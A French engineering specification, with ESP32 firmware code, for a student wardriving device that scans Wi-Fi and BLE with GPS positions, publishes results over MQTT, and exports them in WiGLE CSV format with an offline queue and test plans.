        ESP_LOGD(TAG, "B %02x:%02x:%02x:%02x:%02x:%02x %4d mfgr=%04x \"%s\"", b->addr[0], b->addr[1],
                 b->addr[2], b->addr[3], b->addr[4], b->addr[5], b->rssi, b->mfgr_id, b->name);
    }
}

static void run_session(void)
{
    scan_session_t *s = cloud_session_begin();                 // emplacement de la file (F12)
    int64_t t0 = esp_timer_get_time();
    memset(s, 0, sizeof *s);

    s->id = next_id();
    s->start_utc = time_is_valid() ? (int64_t)time(NULL) : 0;

    gps_read(&s->fix[0], GPS_WAIT_S);  s->fix_t_off[0] = secs(t0);  esp_task_wdt_reset();
    if (!time_is_valid() && s->fix[0].valid && s->fix[0].utc > 0) time_set_utc(s->fix[0].utc);   // F10-10

    bool passive = WIFI_PASSIVE_EVERY > 0 && s->id % WIFI_PASSIVE_EVERY == 0;
    s->wifi_count = wifi_scan_run(s->wifi, WIFI_MAX, t0, passive, &s->wifi_ignored);   esp_task_wdt_reset();
    gps_read(&s->fix[1], 0);           s->fix_t_off[1] = secs(t0);
    s->ble_count = ble_scan_run(s->ble, BLE_MAX, BLE_SCAN_MS, t0, &s->ble_ignored);    esp_task_wdt_reset();
    gps_read(&s->fix[2], 0);           s->fix_t_off[2] = secs(t0);
    s->duration_ms = (uint32_t)((esp_timer_get_time() - t0) / 1000);

    ESP_LOGI(TAG, "#%lu fix %d%d%d | %d Wi-Fi (+%u ign.) | %d BLE (+%u ign.) | %lu ms", (unsigned long)s->id,
             s->fix[0].valid, s->fix[1].valid, s->fix[2].valid, s->wifi_count, s->wifi_ignored,
             s->ble_count, s->ble_ignored, (unsigned long)s->duration_ms);
    log_details(s);
    cloud_session_commit();                                    // la session entre dans la file
    diag_print_mem("session");
    diag_print_stack("scan_task", NULL);
}

static void scan_task(void *arg)
{
    ESP_ERROR_CHECK(esp_task_wdt_add(NULL));
    int64_t last = 0, next = esp_timer_get_time();
    for (;;) {
        int64_t now = esp_timer_get_time();
        if (now < next) {
            uint32_t bits = 0, ms = (uint32_t)((next - now) / 1000);
            xTaskNotifyWait(0, UINT32_MAX, &bits, pdMS_TO_TICKS(ms < WDT_SLICE_MS ? ms : WDT_SLICE_MS));
            esp_task_wdt_reset();
            if (bits & NOTIF_RECONF) next = last + (int64_t)s_interval_s * 1000000;
            if (!(bits & NOTIF_SCAN_NOW)) continue;
        }
        last = esp_timer_get_time();
        run_session();
        next = last + (int64_t)s_interval_s * 1000000;          // 0 = continu : immédiat
    }
}

esp_err_t session_start(void)
{
    settings_load();                                           // F13
    BaseType_t ok = xTaskCreate(scan_task, "scan_task", SCAN_TASK_STACK, NULL, SCAN_TASK_PRIO, &s_task);
    return ok == pdPASS ? ESP_OK : ESP_ERR_NO_MEM;
}

void session_request_now(void) { if (s_task) xTaskNotify(s_task, NOTIF_SCAN_NOW, eSetBits); }

esp_err_t session_set_interval(uint32_t s)
{
    if (s != 0 && (s < 60 || s > 3600)) return ESP_ERR_INVALID_ARG;
    if (s != s_interval_s) settings_save_interval(s);          // F13
    s_interval_s = s;
    if (s_task) xTaskNotify(s_task, NOTIF_RECONF, eSetBits);
    ESP_LOGI(TAG, "intervalle %lu s%s", (unsigned long)s, s ? "" : " (continu)");
    return ESP_OK;
}

uint32_t session_get_interval(void) { return s_interval_s; }
```

`gps_read(&pos, 0)` fait une seule requête et ne journalise l'absence de fix qu'en D (positions 1 et 2). En attendant les réglages (F13), l'intervalle vient de `SCAN_INTERVAL_S` ou de l'option `CONFIG_APP_SESSION_INTERVAL_S` ; en attendant la file (F12), `cloud_session_begin()` fournit un emplacement unique en PSRAM.

Dans `app_config.h` : `SCAN_INTERVAL_S 300`, `SCAN_TASK_STACK 4096`, `SCAN_TASK_PRIO 3`, `WIFI_PASSIVE_EVERY 5`. `time_set_utc(t)` (ajoutée à `time.c`, F6) appelle `settimeofday()` et journalise W « heure réglée par le GNSS ». La priorité reste sous celles des tâches système (Wi-Fi, lwIP, NimBLE, esp\_modem) : les vérifier avec `diag_print_tasks()`.

**Étapes de dev**

1. `scan_task` avec une session vide (identifiant et log), intervalle 60 s, emplacement fourni par un `cloud_session_begin()` provisoire (un tableau statique).
2. `next_id()` et continuité après redémarrage (F10-T2).
3. Brancher position 0, puis Wi-Fi, puis positions 1 et 2, puis BLE, une étape à la fois.
4. `session_request_now()` et `session_set_interval()`, y compris 0 (continu).
5. Mesurer durée et pile minimale ; ajuster `SCAN_TASK_STACK` (marge ≥ 1 Ko) et le budget.
6. **Jalon :** capture de 20 sessions consécutives, puis d'un trajet à pied (F10-T8).

**Points d'attention.** La session fait 6 à 11 Ko : jamais en variable locale, jamais copiée. Ne pas utiliser `vTaskDelay(intervalle)` : impossible à interrompre, dérive, et déclenche le watchdog. En mode continu, chaque étape bloquante rend la main au système (scans, AT), donc pas de famine des autres tâches, mais la file de `cloud` se remplit plus vite qu'elle ne se vide si le réseau est lent. Usure de la flash : une écriture NVS par session (≈ 525 000 par an en continu à 60 s) ; en continu, réserver les identifiants par blocs de 100.

**Logs.** I : résumé (`I session: #17 fix 111 | 23 Wi-Fi (+0 ign.) | 41 BLE (+3 ign.) | 38200 ms`), changement d'intervalle. D : une ligne par réseau (`W …`) et par appareil (`B …`). W : identifiant non sauvegardé.

**Debug.** Intervalle 60 s pendant le développement ; `idf.py monitor --timestamps` pour vérifier l'absence de dérive. Pour isoler une étape lente, comparer les durées de `gps`, `wifi_scan` et `ble_scan`. `--print-filter "session:D *:I"` affiche le détail des observations sans le bruit des autres composants.

**RAM.** La session vit dans la file de F12 (aucune RAM propre ici) ; pile `scan_task` 4 Ko. Aucune allocation dynamique dans la boucle.

**Tests**

| ID | Type | Procédure | Critère d'acceptation |
| --- | --- | --- | --- |
| F10-T1 | Système | Intervalle 60 s, 1 h. | 60 sessions (± 1) ; écart entre débuts 60 s ± 1 s, sans dérive. |
| F10-T2 | Intégration | 3 sessions, reset, 3 sessions. | Identifiants consécutifs, sans trou ni répétition. |
| F10-T3 | Robustesse | En intérieur, Wi-Fi arrêté par `esp_wifi_stop()` dans un test. | Session complète, positions invalides, `wifi_count = −1`. |
| F10-T4 | Intégration | `session_request_now()` pendant l'attente, puis pendant une session. | 1) session en moins de 1 s. 2) une seule session supplémentaire juste après la courante. |
| F10-T5 | Intégration | Intervalle 3600 s, puis `session_set_interval(60)` ; puis 59, 3601 et 0. | Session suivante au plus 60 s après la précédente ; 59 et 3601 refusés ; 0 enchaîne les sessions. |
| F10-T6 | Analyse | Durées de 50 sessions dehors et dedans. | Maximum < 60 s ; budget mis à jour avec les valeurs mesurées. |
| F10-T7 | Endurance | Mode continu, 3 h. | Aucun déclenchement du watchdog ; minimum de RAM stable. |
| F10-T8 | Système | Trajet à pied de 1 km, mode continu, puis lignes WiGLE (F12) tracées sur une carte. | Les trois positions d'une session sont distinctes ; chaque réseau est placé sur le trajet, pas au point de départ de sa session. |
| F10-T9 | Robustesse | Serveur SNTP inaccessible, démarrage dehors. | Heure réglée par le GNSS (W) ; `FirstSeen` des lignes WiGLE à ± 2 s de l'heure réelle. |

## F11 — Connexion MQTT, présence et LWT

**Objectif.** Maintenir une connexion au broker par-dessus PPP, annoncer la présence du boîtier (`online` / `offline`), s'abonner aux commandes et exposer l'état de connexion au reste du firmware.

**Exigences**

| ID | Exigence | Niveau | Vérif. |
| --- | --- | --- | --- |
| F11-01 | Connexion avec `client_id = DEVICE_ID`, keepalive 60 s, reconnexion automatique toutes les 10 s. | DOIT | T |
| F11-02 | À chaque connexion : `online` publié retenu (QoS 1) sur `ecole/<id>/status`, abonnement à `ecole/<id>/cmd` (QoS 1). | DOIT | T |
| F11-03 | Dernière volonté (LWT) : `offline` retenu (QoS 1) sur `status`, publié par le broker si le boîtier disparaît. | DOIT | T |
| F11-04 | `cloud_is_connected()` vrai uniquement entre `MQTT_EVENT_CONNECTED` et `MQTT_EVENT_DISCONNECTED`. | DOIT | T |
| F11-05 | Les erreurs de connexion sont journalisées avec leur cause (TCP, TLS, refus du broker). | DOIT | D |
| F11-06 | Connexion chiffrée `mqtts://` avec vérification du certificat par le bundle ESP-IDF. | PEUT | D |
| F11-07 | Compteur de connexions et de déconnexions. | DEVRAIT | D |

**Possible / pas possible.** Le LWT n'est publié qu'en cas de disparition non annoncée, et seulement après 1,5 × keepalive (90 s ici) : `offline` n'est pas instantané. Sur un broker public, n'importe qui peut lire les topics et publier des commandes : pas de confidentialité ni d'authentification sans TLS et identifiants (F13 en tient compte). Le NAT de l'opérateur peut fermer une connexion TCP inactive : le keepalive de 60 s la maintient et détecte une coupure silencieuse en moins de 2 min. QoS 1 garantit « au moins une fois », donc des doublons sont possibles. Le client n'est pas utilisable avant la première IP : il échoue puis réessaie seul.

**Fonctionnement.** esp-mqtt tourne dans sa propre tâche et prévient le firmware par des événements (`esp_mqtt_client_register_event`). Il gère lui-même la connexion TCP (ou TLS), le keepalive (PINGREQ / PINGRESP), la reconnexion, et garde dans une « outbox » les messages QoS 1 en attente d'accusé (PUBACK). Le firmware ne fait que réagir : publier `online` et s'abonner à chaque `CONNECTED`, tenir à jour un bit d'état, transmettre les messages reçus à F13, signaler les PUBACK à F12.

| Événement | Action |
| --- | --- |
| `MQTT_EVENT_CONNECTED` | Bit `CONNECTED` ; publier `online` ; s'abonner à `cmd` |
| `MQTT_EVENT_DISCONNECTED` | Effacer le bit ; journaliser (W) |
| `MQTT_EVENT_PUBLISHED` | Si `msg_id` reçu, le mémoriser ; bit `PUBACK` (F12) |
| `MQTT_EVENT_DATA` | Transmettre topic et contenu à `commands.c` (F13) |
| `MQTT_EVENT_ERROR` | Journaliser type et code (E) |

**Implémentation** — `components/cloud/mqtt.c` (`REQUIRES core` ; `PRIV_REQUIRES mqtt esp-tls` ; `espressif/mqtt` déclaré dans `idf_component.yml`)

```c
#include <string.h>
#include "mqtt_client.h"
#include "freertos/event_groups.h"
#include "esp_check.h"
#include "diag.h"
#include "cloud_priv.h"          // g_mqtt, s_eg, BIT_*, s_last_puback_id, TOPIC(), commands_on_data()
#include "app_config.h"          // DEVICE_ID, MQTT_URI

// cloud_priv.h : #define TOPIC(x) "ecole/" DEVICE_ID "/" x

static const char *TAG = "cloud";
esp_mqtt_client_handle_t g_mqtt;
EventGroupHandle_t s_eg;
volatile int s_last_puback_id = -1;
static uint32_t s_connects, s_disconnects;

static void on_mqtt(void *arg, esp_event_base_t base, int32_t id, void *data)
{
    esp_mqtt_event_handle_t e = data;
    switch ((esp_mqtt_event_id_t)id) {
    case MQTT_EVENT_CONNECTED:
        s_connects++;
        xEventGroupSetBits(s_eg, BIT_CONNECTED);
        esp_mqtt_client_publish(g_mqtt, TOPIC("status"), "online", 0, 1, 1);
        esp_mqtt_client_subscribe(g_mqtt, TOPIC("cmd"), 1);
        ESP_LOGI(TAG, "connecté (n°%lu)", (unsigned long)s_connects);
        diag_print_mem("mqtt");
        break;
    case MQTT_EVENT_DISCONNECTED:
        s_disconnects++;
        xEventGroupClearBits(s_eg, BIT_CONNECTED);
        ESP_LOGW(TAG, "déconnecté");
        break;
    case MQTT_EVENT_PUBLISHED:
        s_last_puback_id = e->msg_id;                         // F12
        xEventGroupSetBits(s_eg, BIT_PUBACK);
        break;
    case MQTT_EVENT_DATA:
        commands_on_data(e);                                  // F13
        break;
    case MQTT_EVENT_ERROR:
        if (e->error_handle->error_type == MQTT_ERROR_TYPE_TCP_TRANSPORT)
            ESP_LOGE(TAG, "transport : tls=0x%x errno=%d", e->error_handle->esp_tls_last_esp_err,
                     e->error_handle->esp_transport_sock_errno);
        else if (e->error_handle->error_type == MQTT_ERROR_TYPE_CONNECTION_REFUSED)
            ESP_LOGE(TAG, "refusé par le broker : code %d", e->error_handle->connect_return_code);
        else
            ESP_LOGE(TAG, "erreur type %d", e->error_handle->error_type);
        break;
    default:
        break;
    }
}

esp_err_t cloud_start(void)
{
    s_eg = xEventGroupCreate();
    const esp_mqtt_client_config_t cfg = {
        .broker.address.uri = MQTT_URI,
        // TLS (F11-06) : URI en mqtts://...:8883 et
        // .broker.verification.crt_bundle_attach = esp_crt_bundle_attach,
        .credentials.client_id = DEVICE_ID,
        .session.keepalive = 60,
        .session.last_will = { .topic = TOPIC("status"), .msg = "offline", .msg_len = 7, .qos = 1, .retain = 1 },
        .network.reconnect_timeout_ms = 10000,
        .network.timeout_ms = 10000,
        .buffer.size = 2048,
        .buffer.out_size = MSG_MAX_BYTES + 256,
    };
    g_mqtt = esp_mqtt_client_init(&cfg);
    if (!g_mqtt) return ESP_ERR_NO_MEM;
    esp_mqtt_client_register_event(g_mqtt, ESP_EVENT_ANY_ID, on_mqtt, NULL);
    ESP_RETURN_ON_ERROR(esp_mqtt_client_start(g_mqtt), TAG, "start");
    return cloud_task_start();                                // F12 : envoi + supervision
}

bool cloud_is_connected(void) { return xEventGroupGetBits(s_eg) & BIT_CONNECTED; }
```

`cloud_priv.h` est un en-tête privé du composant (hors `include/`) : il partage les variables entre `mqtt.c`, `queue.c` et `commands.c` sans les exposer aux autres composants.

**Étapes de dev**

1. Choisir le broker (école, sinon broker public de test) ; tester d'abord depuis le PC avec `mosquitto_sub` / `mosquitto_pub`.
2. `cloud_start()` avec les événements `CONNECTED` / `DISCONNECTED` / `ERROR` uniquement.
3. Ajouter `online`, LWT et abonnement ; vérifier dans MQTT Explorer (F11-T1, F11-T2).
4. `MQTT_EVENT_DATA` : d'abord un simple log du topic et du contenu, F13 viendra ensuite.
5. Robustesse : antenne retirée (F11-T3).
6. Optionnel : TLS (F11-T5).

**Points d'attention.** `e->topic` et `e->data` ne sont **pas** terminés par `\0` : toujours utiliser `topic_len` / `data_len`. Un message plus grand que `buffer.size` arrive en plusieurs `MQTT_EVENT_DATA` (`current_data_offset`, `total_data_len`). Le handler tourne dans la tâche MQTT : pas d'attente, pas de commande AT, pas de traitement long. `esp_mqtt_client_publish()` depuis le handler est permis. Le `client_id` doit être unique sur le broker : deux cartes avec le même identifiant se déconnectent mutuellement en boucle. Avec TLS, si `CONFIG_MBEDTLS_HAVE_TIME_DATE` est activé, la validité du certificat dépend de l'heure (F6) ; le TLS ajoute environ 30 à 40 Ko de RAM pendant la poignée de main.

**Mise en œuvre retenue.** Broker : Mosquitto du dossier `server/` (VPS), port 1883 sans TLS, mot de passe et ACL par compte ; les identifiants du boîtier (`MQTT_USER`, `MQTT_PASS`) sont écrits dans `secrets.h` par `server/setup.sh`, et passés à `.credentials` seulement s'ils sont définis. Tableau de bord local au VPS (tunnel SSH). Pour épargner la RAM interne, esp-mqtt est placé en PSRAM (`sdkconfig.defaults`) : pile de la tâche (`CONFIG_MQTT_TASK_STACK_ON_EXTERNAL_MEMORY`), tampons et outbox. Conséquence : **aucune écriture flash ni NVS dans le handler MQTT** (cache désactivé pendant l'écriture, PSRAM inaccessible) ; en F13, la sauvegarde de l'intervalle se fait dans `scan_task` sur `NOTIF_RECONF`, pas dans `on_command()`. `cloud_get_stats()` donne les compteurs F11-07. En attendant F13, `MQTT_EVENT_DATA` journalise topic, taille et début du contenu.

**Logs.** I : connecté (numéro). W : déconnecté. E : erreur avec type et code. D : chaque message reçu (topic, taille).

**Debug.** `esp_log_level_set("mqtt_client", ESP_LOG_DEBUG)` affiche les paquets MQTT côté client. Côté PC : `mosquitto_sub -h <broker> -t 'ecole/esp32c5-01/#' -v` ou MQTT Explorer. Un code `connect_return_code` 5 (non autorisé) ou 2 (identifiant rejeté) vient du broker, pas du réseau. `esp_tls_last_esp_err` à `ESP_ERR_ESP_TLS_CANNOT_RESOLVE_HOSTNAME` signale un problème DNS.

**RAM.** Client MQTT : tâche (6 Ko de pile par défaut), tampons d'entrée 2 Ko et de sortie ≈ 4,3 Ko, outbox (messages QoS 1 non acquittés). Mesurer avec `diag_print_mem("mqtt")` à chaque connexion.

**Tests**

| ID | Type | Procédure | Critère d'acceptation |
| --- | --- | --- | --- |
| F11-T1 | Système | Démarrage, `mosquitto_sub` sur `ecole/esp32c5-01/#`. | `online` reçu (retenu) moins de 60 s après l'IP. |
| F11-T2 | Système | Alimentation de la carte coupée. | `offline` reçu entre 60 et 120 s après la coupure. |
| F11-T3 | Robustesse | Antenne retirée 3 min puis remise. | Déconnexion détectée ; reconnexion et `online` moins de 60 s après le retour de l'IP. |
| F11-T4 | Intégration | `mosquitto_pub -t ecole/esp32c5-01/cmd -m hello`. | Message affiché avec la bonne taille, sans caractères parasites. |
| F11-T5 | Intégration | URI `mqtts://` vers un broker à certificat public. | Connexion établie ; avec un faux nom d'hôte, échec TLS journalisé. |
| F11-T6 | Endurance | 24 h connecté (avec F14). | Aucune déconnexion non expliquée ; minimum de RAM stable après chaque reconnexion. |

## F12 — Export WiGLE CSV et file hors ligne

**Objectif.** Publier chaque observation Wi-Fi et BLE au format **WiGLE CSV 1.6**, directement téléversable sur wigle.net, avec une file bornée tant que MQTT n'est pas disponible, et ne considérer une session envoyée qu'après accusé de réception de chaque message.

**Exigences**

| ID | Exigence | Niveau | Vérif. |
| --- | --- | --- | --- |
| F12-01 | Format WiGLE CSV 1.6 : ligne de pré-en-tête `WigleWifi-1.6,…`, ligne d'en-tête des 14 colonnes, une ligne par observation, `Type` = `WIFI` ou `BLE`, heures UTC `AAAA-MM-JJ hh:mm:ss`, guillemets CSV si nécessaire. | DOIT | T |
| F12-02 | Ligne Wi-Fi : BSSID, SSID, capacités au format Android (`[WPA2-PSK-CCMP][WPS][ESS]`), instant, voie, fréquence centrale en MHz, RSSI, latitude, longitude (7 décimales), altitude (m entiers), précision (m), RCOIs si F8-08, `MfgrId` vide. | DOIT | T |
| F12-03 | Ligne BLE : adresse, nom, `Misc [LE]`, instant, voie 0, fréquence vide, RSSI, position, `MfgrId` = Company ID en décimal s'il est connu. | DOIT | T |
| F12-04 | Position d'une ligne = la position valide de la session la plus proche dans le temps de l'observation ; sans aucune position valide, pas de ligne, et l'observation est comptée (`nofix`). | DOIT | T |
| F12-05 | Chaque message MQTT sur `ecole/<id>/wigle` est un fichier WiGLE complet (deux lignes d'en-tête + lignes) de taille ≤ `MSG_MAX_BYTES` ; une session occupe autant de messages que nécessaire. | DOIT | T |
| F12-06 | Après le dernier message WiGLE, un résumé JSON sur `ecole/<id>/sessions` (identifiant, heure, durée, positions, compteurs, lignes, `nofix`, messages) marque la session comme complète. | DOIT | T |
| F12-07 | Chaque message attend son PUBACK ; une coupure reprend au premier message non acquitté. | DOIT | T |
| F12-08 | File de `CLOUD_QUEUE_LEN` sessions (en PSRAM si le module en a) ; pleine, la plus ancienne qui n'est pas en cours d'envoi est jetée et comptée. | DOIT | T |
| F12-09 | Outil PC qui collecte les messages dans un seul fichier WiGLE téléversable. | DEVRAIT | T |
| F12-10 | Flux détaillé `ecole/<id>/ext` (JSON par ligne) avec les champs que WiGLE ne porte pas. | PEUT | T |

**Possible / pas possible.** Le format WiGLE CSV n'est pas une norme : c'est le format de l'application Android, décrit sur api.wigle.net. Les capacités Wi-Fi sont reconstruites à partir du mode d'authentification d'ESP-IDF : WPA3 et entreprise sont approchés (`[WPA3-SAE-…]`, `[WPA2-EAP-…]`), MFP et gestion fine des suites ne sont pas connus. Pour le BLE, WiGLE attend dans `Frequency` la classe d'appareil Android : l'ESP32-C5 ne la connaît pas, la colonne reste vide. La précision est **estimée** : HDOP × 5 m si le modem donne le HDOP, sinon `GNSS_DEFAULT_ACC_M`. Une observation sans position est inutilisable par WiGLE : elle n'est pas émise (comme le fait Kismet). Le firmware ne téléverse pas lui-même sur wigle.net : cela demanderait de stocker une clé d'API dans la carte ; le téléversement se fait depuis le PC. Ce que WiGLE ne peut pas porter (modes PHY, largeur de bande, chiffrement de groupe, pays, FTM, nature de l'adresse BLE, UUID, puissance) part dans le flux `ext` (F12-10).

**Colonnes**

| Colonne | Wi-Fi | BLE |
| --- | --- | --- |
| `MAC` | BSSID `aa:bb:cc:dd:ee:ff` | adresse BLE |
| `SSID` | SSID (vide si caché) | nom annoncé (vide si absent) |
| `AuthMode` | `[WPA2-PSK-CCMP][ESS]`, `[ESS]` si ouvert | `Misc [LE]` |
| `FirstSeen` | UTC, heure GNSS de préférence | idem |
| `Channel` | voie primaire | `0` |
| `Frequency` | 2,4 GHz : 2407 + 5 × voie (2484 pour 14) ; 5 GHz : 5000 + 5 × voie | vide |
| `RSSI` | meilleur RSSI de la session | idem |
| `CurrentLatitude`, `CurrentLongitude` | position la plus proche dans le temps | idem |
| `AltitudeMeters`, `AccuracyMeters` | entier ; décimal | idem |
| `RCOIs` | OI séparés par des espaces (F8-08), sinon vide | vide |
| `MfgrId` | vide | Company ID décimal (ex. 76 = Apple, 117 = Samsung) |
| `Type` | `WIFI` | `BLE` |

Exemple produit par le code ci-dessous (test F12-T1) :

```
WigleWifi-1.6,appRelease=1.0.0,model=ESP32-C5,release=v6.3,device=esp32c5-01,display=,board=ESP32-C5-WROOM-1,brand=Espressif,star=Sol,body=3,subBody=0
MAC,SSID,AuthMode,FirstSeen,Channel,Frequency,RSSI,CurrentLatitude,CurrentLongitude,AltitudeMeters,AccuracyMeters,RCOIs,MfgrId,Type
a4:2b:b0:11:22:33,"Café, ""libre""",[WPA2-PSK-CCMP][ESS],2026-12-07 12:33:17,149,5745,-67,48.8570000,2.3530000,36,10.0,,,WIFI
86:76:3f:4c:f0:3b,,[WPA2-PSK-CCMP][WPA3-SAE-CCMP][WPS][ESS],2026-12-07 12:33:02,1,2412,-89,48.8566000,2.3522000,35,4.5,,,WIFI
d0:03:df:c1:ed:ad,Galaxy Buds,Misc [LE],2026-12-07 12:33:05,0,,-77,48.8566000,2.3522000,35,4.5,,117,BLE
```

**Fonctionnement.** La file est un **pool** de `CLOUD_QUEUE_LEN` + 1 emplacements de session, alloué une fois (PSRAM si disponible) : `scan_task` remplit directement l'emplacement libre (`cloud_session_begin()`), puis l'ajoute en fin de file (`cloud_session_commit()`). `cloud_task` prend la tête de file, la marque « en cours d'envoi », l'encode par morceaux avec `wigle_chunk()` : chaque morceau est un fichier WiGLE complet qui tient dans `MSG_MAX_BYTES`. Chaque morceau est publié en QoS 1 et attend son PUBACK ; les curseurs (`s_wi`, `s_bi`) n'avancent qu'après. Le résumé JSON part en dernier. File pleine : `cloud_session_commit()` jette la plus ancienne session qui n'est pas en cours d'envoi. Un mutex protège l'ordre de la file ; les données d'une session ne sont jamais copiées.

**Implémentation** — `components/cloud/wigle.c` (fonctions pures : compilable et testable sur PC avec `-DHOST_TEST`)

```c
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <math.h>
#include <time.h>
#include "esp_wifi_types.h"
#include "types.h"
#include "app_config.h"     // GNSS_UERE_M, GNSS_DEFAULT_ACC_M
#include "wigle.h"

static const char *s_hdr;                        // 2 lignes d'en-tête, fixées par wigle_init()

void wigle_init(const char *hdr) { s_hdr = hdr; }

int wigle_freq_mhz(uint8_t ch)
{
    if (ch == 14) return 2484;
    return ch < 14 ? 2407 + 5 * ch : 5000 + 5 * ch;
}

// Capacités : wifi_caps_str() du composant scanners (F8), format Android [WPA2-PSK-CCMP][WPS][ESS].

// Champ CSV : guillemets si virgule ou guillemet ; caractères de contrôle remplacés par '?'
void wigle_csv_str(char *b, size_t n, const char *s)
{
    bool q = strpbrk(s, ",\"") != NULL;
    size_t k = 0;
    if (q) b[k++] = '"';
    for (; *s && k + 3 < n; s++) {
        char c = ((unsigned char)*s < 0x20 || *s == 0x7f) ? '?' : *s;
        if (c == '"') b[k++] = '"';
        b[k++] = c;
    }
    if (q) b[k++] = '"';
    b[k] = '\0';
}

// Indice de la position valide la plus proche dans le temps, ou -1
static int fix_for(const scan_session_t *s, uint16_t t)
{
    int best = -1, bd = 1 << 30;
    for (int i = 0; i < 3; i++) {
        int d = abs((int)t - (int)s->fix_t_off[i]);
        if (s->fix[i].valid && d < bd) { bd = d; best = i; }
    }
    return best;
}

static bool row_time(const scan_session_t *s, int f, uint16_t t_off, char ts[20])
{
    int64_t t;
    if (s->fix[f].utc > 0)  t = s->fix[f].utc + (int64_t)t_off - s->fix_t_off[f];   // heure GNSS
    else if (s->start_utc > 0) t = s->start_utc + t_off;                           // heure système
    else return false;
    time_t tt = (time_t)t; struct tm tm;
    gmtime_r(&tt, &tm);
    strftime(ts, 20, "%Y-%m-%d %H:%M:%S", &tm);
    return true;
}

static float acc_m(const gps_position_t *p) { return p->hdop > 0 ? p->hdop * GNSS_UERE_M : GNSS_DEFAULT_ACC_M; }

// Une ligne ; renvoie sa longueur, ou -1 si pas de position / pas d'heure
int wigle_wifi_row(char *b, size_t n, const scan_session_t *s, const wifi_obs_t *o)
{
    char ssid[100], auth[64], ts[20];
    int f = fix_for(s, o->t_off_s);
    if (f < 0 || !row_time(s, f, o->t_off_s, ts)) return -1;
    const gps_position_t *p = &s->fix[f];
    wigle_csv_str(ssid, sizeof ssid, o->ssid);
    wifi_caps_str(o, auth, sizeof auth);
    int k = snprintf(b, n, "%02x:%02x:%02x:%02x:%02x:%02x,%s,%s,%s,%u,%d,%d,%.7f,%.7f,%ld,%.1f,,,WIFI\n",
                     o->bssid[0], o->bssid[1], o->bssid[2], o->bssid[3], o->bssid[4], o->bssid[5],
                     ssid, auth, ts, o->channel, wigle_freq_mhz(o->channel), o->rssi,
                     p->lat, p->lon, lroundf(p->alt_m), (double)acc_m(p));
    return (k > 0 && (size_t)k < n) ? k : -1;
}

int wigle_ble_row(char *b, size_t n, const scan_session_t *s, const ble_obs_t *o)
{
    char name[100], ts[20], mfgr[8] = "";
    int f = fix_for(s, o->t_off_s);
    if (f < 0 || !row_time(s, f, o->t_off_s, ts)) return -1;
    const gps_position_t *p = &s->fix[f];
    wigle_csv_str(name, sizeof name, o->name);
    if (o->mfgr_id != 0xFFFF) snprintf(mfgr, sizeof mfgr, "%u", o->mfgr_id);
    int k = snprintf(b, n, "%02x:%02x:%02x:%02x:%02x:%02x,%s,Misc [LE],%s,0,,%d,%.7f,%.7f,%ld,%.1f,,%s,BLE\n",
                     o->addr[0], o->addr[1], o->addr[2], o->addr[3], o->addr[4], o->addr[5],
                     name, ts, o->rssi, p->lat, p->lon, lroundf(p->alt_m), (double)acc_m(p), mfgr);
    return (k > 0 && (size_t)k < n) ? k : -1;
}

// Remplit buf avec un fichier WiGLE complet (en-têtes + lignes) à partir des curseurs *wi / *bi, qu'il avance.
// Renvoie la longueur, ou 0 s'il ne reste aucune ligne. *skipped compte les observations sans position.
int wigle_chunk(const scan_session_t *s, int *wi, int *bi, char *buf, size_t len, int *skipped)
{
    char row[256];
    int k = snprintf(buf, len, "%s", s_hdr), hdr = k;
    for (; *wi < s->wifi_count; (*wi)++) {
        int r = wigle_wifi_row(row, sizeof row, s, &s->wifi[*wi]);
        if (r < 0) { (*skipped)++; continue; }
        if ((size_t)(k + r) >= len) return k;          // plein : la suite au prochain message
        memcpy(buf + k, row, (size_t)r + 1); k += r;
    }
    for (; *bi < s->ble_count; (*bi)++) {
        int r = wigle_ble_row(row, sizeof row, s, &s->ble[*bi]);
        if (r < 0) { (*skipped)++; continue; }
        if ((size_t)(k + r) >= len) return k;
        memcpy(buf + k, row, (size_t)r + 1); k += r;
    }
    return k == hdr ? 0 : k;
}
```

`components/cloud/queue.c` (code de référence ; dans le projet : `PRIV_REQUIRES esp_hw_support mqtt cjson esp_timer esp_app_format scanners`, écarts listés plus bas)

```c
#include <math.h>
#include <string.h>
#include "cJSON.h"
#include "esp_heap_caps.h"
#include "esp_memory_utils.h"         // esp_ptr_external_ram()
#include "esp_timer.h"
#include "esp_task_wdt.h"
#include "esp_app_desc.h"
#include "esp_check.h"
#include "freertos/semphr.h"
#include "cloud_priv.h"
#include "cellular.h"
#include "wigle.h"
#include "app_config.h"

#define POOL (CLOUD_QUEUE_LEN + 1)                 // CLOUD_QUEUE_LEN >= 2
static const char *TAG = "cloud";
static scan_session_t *s_pool;                     // POOL emplacements (PSRAM si disponible)
static uint8_t s_order[CLOUD_QUEUE_LEN];           // file : indices, du plus ancien au plus récent
static int s_count, s_filling, s_busy = -1;        // s_busy : emplacement en cours d'envoi
static SemaphoreHandle_t s_lock;
static char s_buf[MSG_MAX_BYTES], s_hdr[320];
static uint32_t s_cur_id = UINT32_MAX;             // reprise d'une session partiellement envoyée
static int s_wi, s_bi, s_parts, s_rows, s_nofix;
uint32_t g_sent, g_dropped, g_failed, g_rows, g_nofix;

scan_session_t *cloud_session_begin(void) { return &s_pool[s_filling]; }   // appelée par scan_task

void cloud_session_commit(void)                                              // appelée par scan_task
{
    xSemaphoreTake(s_lock, portMAX_DELAY);
    if (s_count == CLOUD_QUEUE_LEN) {                     // pleine : la plus ancienne non en cours d'envoi
        int k = (s_order[0] == s_busy) ? 1 : 0;
        g_dropped++;
        ESP_LOGW(TAG, "file pleine : #%lu perdue", (unsigned long)s_pool[s_order[k]].id);
        memmove(&s_order[k], &s_order[k + 1], (size_t)(s_count - k - 1));
        s_count--;
    }
    s_order[s_count++] = (uint8_t)s_filling;
    for (int i = 0; i < POOL; i++) {                      // prochain emplacement libre
        bool used = (i == s_busy);
        for (int j = 0; j < s_count; j++) used |= (s_order[j] == i);
        if (!used) { s_filling = i; break; }
    }
    xSemaphoreGive(s_lock);
}

static esp_err_t publish_wait(const char *topic, const char *data, int len)
{
    xEventGroupClearBits(s_eg, BIT_PUBACK);
    int mid = esp_mqtt_client_publish(g_mqtt, topic, data, len, 1, 0);
    if (mid < 0) { ESP_LOGW(TAG, "publication refusée (%d)", mid); return ESP_FAIL; }   // -2 : outbox pleine
    int64_t end = esp_timer_get_time() + 10LL * 1000000;
    while (esp_timer_get_time() < end) {
        EventBits_t b = xEventGroupWaitBits(s_eg, BIT_PUBACK, pdTRUE, pdFALSE, pdMS_TO_TICKS(1000));
        if ((b & BIT_PUBACK) && s_last_puback_id == mid) return ESP_OK;
        esp_task_wdt_reset();
    }
